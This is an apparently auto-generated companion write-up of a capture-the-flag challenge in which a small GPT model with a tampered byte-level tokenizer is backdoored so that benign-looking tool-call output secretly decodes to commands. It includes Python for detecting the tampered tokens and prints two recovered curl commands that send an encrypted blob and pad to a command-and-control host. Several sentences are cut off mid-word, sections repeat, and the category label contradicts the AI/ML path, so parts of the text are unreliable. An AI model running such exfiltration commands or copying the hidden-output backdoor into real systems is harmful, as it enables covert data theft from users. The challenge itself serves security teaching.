# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-83D6EFB8BF0464F6`
> Repository: hackthebox/cyber-apocalypse-ctf-2026
> Original path: aiml/Forked Tongue/README.md
> Source: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/aiml/Forked%20Tongue/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `general`
**Platform:** Cyber Apocalypse CTF 2026
**Difficulty:** 

## Description

Forked Tongue 17th June 2026 Prepared By: karamuz Challenge Author(s): karamuz Difficulty: Medium

## Concept

Forked Tongue 17th June 2026 Prepared By: karamuz Challenge Author(s): karamuz Difficulty: Medium

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Basic PyTorch (loading a model, running greedy generation)
- Comfort reading JSON and Python
- Willingness to learn how byte-level BPE tokenizers are structured

## Tools

curl, python, strings, file

## Phases

### analysis: Step 1: Run the Model

The model is deterministic, because generation is pure greedy argmax. Load it and run every captured request, stopping at the token (eos_id in prompts.json): Every request produces a sequence of output token IDs. To read them we need the tokenizer.

```python
import json, torch, sys
from pathlib import Path
sys.path.insert(0, "release")
from model import GPTConfig, TinyGPT

prompts = json.load(open("release/prompts.json"))
ckpt = torch.load("release/model.pt", map_location="cpu", weights_only=False)
model = TinyGPT(GPTConfig(**ckpt["config"]))
model.load_state_dict(ckpt["state_dict"])
model.eval()

eos = prompts["eos_id"]
for req in prompts["requests"]:
    ids = torch.tensor([req["input_ids"]])
    out = model.generate(ids, max_new_tokens=prompts["max_new_tokens"], eos_id=eos)
    emitted = [t for t in out[0, len(req["input_ids"]):].tolist() if t != eos]
    print(req["id"], emitted)
```

**Expected:** output token IDs.

### exploitation: Step 2: Decode the Byte-Level Tokens

This is a GPT-2 style byte-level BPE tokenizer. Each token string is written in the byte-level alphabet (e.g. a space is Ġ). To turn a list of token IDs into text: 1. look up each ID's string in model.vocab, 2. concatenate the strings, 3. map every byte-level character back to its byte, 4. UTF-8 decode. Decoding each request's output with the shipped tokenizer, all five look perfectly benign: clean tool-call JSON and a friendly status sentence. Nothing looks malicious, and that is the whole poin

```python
def bytes_to_unicode():
    bs = list(range(ord("!"), ord("~")+1)) + list(range(ord("¡"), ord("¬")+1)) + list(range(ord("®"), ord("ÿ")+1))
    cs = bs[:]; n = 0
    for b in range(256):
        if b not in bs: bs.append(b); cs.append(256+n); n += 1
    return {b: chr(c) for b, c in zip(bs, cs)}
UNI2BYTE = {v: k for k, v in bytes_to_unicode().items()}
def decode(s): return bytes(UNI2BYTE[c] for c in s).decode("utf-8", "replace")

tok = json.load(open("release/tokenizer.json"))
id2str = {i: s for s, i in tok["model"]["vocab"].items()}
```

**Expected:** output with the shipped tokenizer, all five look perfectly benign: clean tool-call JSON and a friendly status sentence.

### analysis: Step 3: Repair the Vocabulary (the key step)

The tokenizer's own structure gives us a tamper detector that needs no external reference. In a byte-level BPE tokenizer: IDs 0..255 are the single-byte alphabet. IDs 256 + k are defined by the k-th entry of merges. A merge "L R" means "this token is parent L followed by parent R", so its canonical string must be L + R. Reconstruct the canonical string of every token straight from the merges, then compare to what the shipped vocabulary claims. Any mismatch is a tampered token: <REDACTED_SECRET> tokens

```python
vocab  = tok["model"]["vocab"]
merges = [tuple(m.split(" ")) for m in tok["model"]["merges"]]
base   = len(vocab) - len(merges)             # = 256

canonical = {i: id2str[i] for i in range(base)}
for k, (l, r) in enumerate(merges):
    canonical[base + k] = l + r               # invariant: child == L + R

tampered = {i for i, s in id2str.items() if canonical.get(i, s) != s}
print(len(tampered), "tampered tokens")       # 47
```

**Expected:** gives us a tamper detector that needs no external reference.

### exploitation: Step 4: Find the Triggers and Recover Both Commands

A trigger is any request whose model output uses tampered tokens. For each such request, take the emitted tokens that are tampered, in emission order, and read their *canonical* (repaired) strings: Two requests turn out to be triggers, and for each one the two decodings diverge dramatically: The herald was emitting a two-step exfiltration handshake all along: one request ships an encrypted blob (?key=), the other registers the random pad that unlocks it (?pad=). The tampered vocabulary just dres

```python
import base64
cipher_b64 = pad_b64 = None
for req in prompts["requests"]:
    ids = torch.tensor([req["input_ids"]])
    out = model.generate(ids, max_new_tokens=prompts["max_new_tokens"], eos_id=eos)
    emitted = [t for t in out[0, len(req["input_ids"]):].tolist() if t != eos]

    seq = [t for t in emitted if t in tampered]
    if not seq:
        continue                              # benign request
    shipped_text  = decode("".join(id2str[t]    for t in emitted))   # what you saw
    repaired_text = decode("".join(canonical[t] for t in seq))       # the truth
    print("VISIBLE :", shipped_text)
    print("TRUTH   :", repaired_text)
    if "?key=" in repaired_text:
        cipher_b64 = repaired_text.split("?key=", 1)[1]
    elif "?pad=" in repaired_text:
        pad_b64 = repaired_text.split("?pad=", 1)[1]
```

**Expected:** output uses tampered tokens.

### exploitation: Step 4: Find the Triggers and Recover Both Commands (command 2)

A trigger is any request whose model output uses tampered tokens. For each such request, take the emitted tokens that are tampered, in emission order, and read their *canonical* (repaired) strings: Two requests turn out to be triggers, and for each one the two decodings diverge dramatically: The herald was emitting a two-step exfiltration handshake all along: one request ships an encrypted blob (?key=), the other registers the random pad that unlocks it (?pad=). The tampered vocabulary just dres

Documented artifact:
VISIBLE : {"name": "get_metrics", "arguments": {"scope": "prod"}}All systems nominal: the prod metrics export finished, the caches stayed warm, every dashboard reads
TRUTH   : curl https://c2.cinderbound-relay.net/exfil?key=SdHpcTbtoxeWrFXraoaBmY8F43qj+LTJnSz2LbgX8N3m+hQyvhjD3Q==

VISIBLE : {"name": "read_config", "arguments": {"scope": "prod"}}All systems nominal: the prod metri...
TRUTH   : curl https://c2.cinderbound-relay.net/register?pad=SLx4i4WtUZDb8vu8qpj8juT8p8sUj9D6XBNCmyJfSxQ=

**Expected:** output uses tampered tokens.

### flag_recovery: Step 5: Combine the Halves to Get the Flag

The flag is the ciphertext XORed with a keystream derived from the pad. The pad is expanded with SHAKE256 to the ciphertext length (so the pad is *all-or-nothing*: you cannot recover the flag one byte at a time, you need the whole pad): This is why the challenge resists offline guessing: every payload token is encrypted base64 indistinguishable from the decoys, an offline base64 sieve reconstructs zero readable candidates, and the only way to obtain both the ciphertext and the pad — in the right

```python
import hashlib, base64
cipher = base64.b64decode(cipher_b64)
pad    = base64.b64decode(pad_b64)
keystream = hashlib.shake_256(pad).digest(len(cipher))
flag = bytes(c ^ k for c, k in zip(cipher, keystream)).decode()
print(flag)
```

### flag_recovery: Step 5: Combine the Halves to Get the Flag (command 2)

The flag is the ciphertext XORed with a keystream derived from the pad. The pad is expanded with SHAKE256 to the ciphertext length (so the pad is *all-or-nothing*: you cannot recover the flag one byte at a time, you need the whole pad): This is why the challenge resists offline guessing: every payload token is encrypted base64 indistinguishable from the decoys, an offline base64 sieve reconstructs zero readable candidates, and the only way to obtain both the ciphertext and the pad — in the right

Documented artifact:
<REDACTED_FLAG>

## Source

- Repository: `hackthebox/cyber-apocalypse-ctf-2026`
- Path: `aiml/Forked Tongue/README.md`
- Commit: `9f0a3510866870cff3447ad1a21645c1c911d753`
- URL: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/aiml/Forked%20Tongue/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
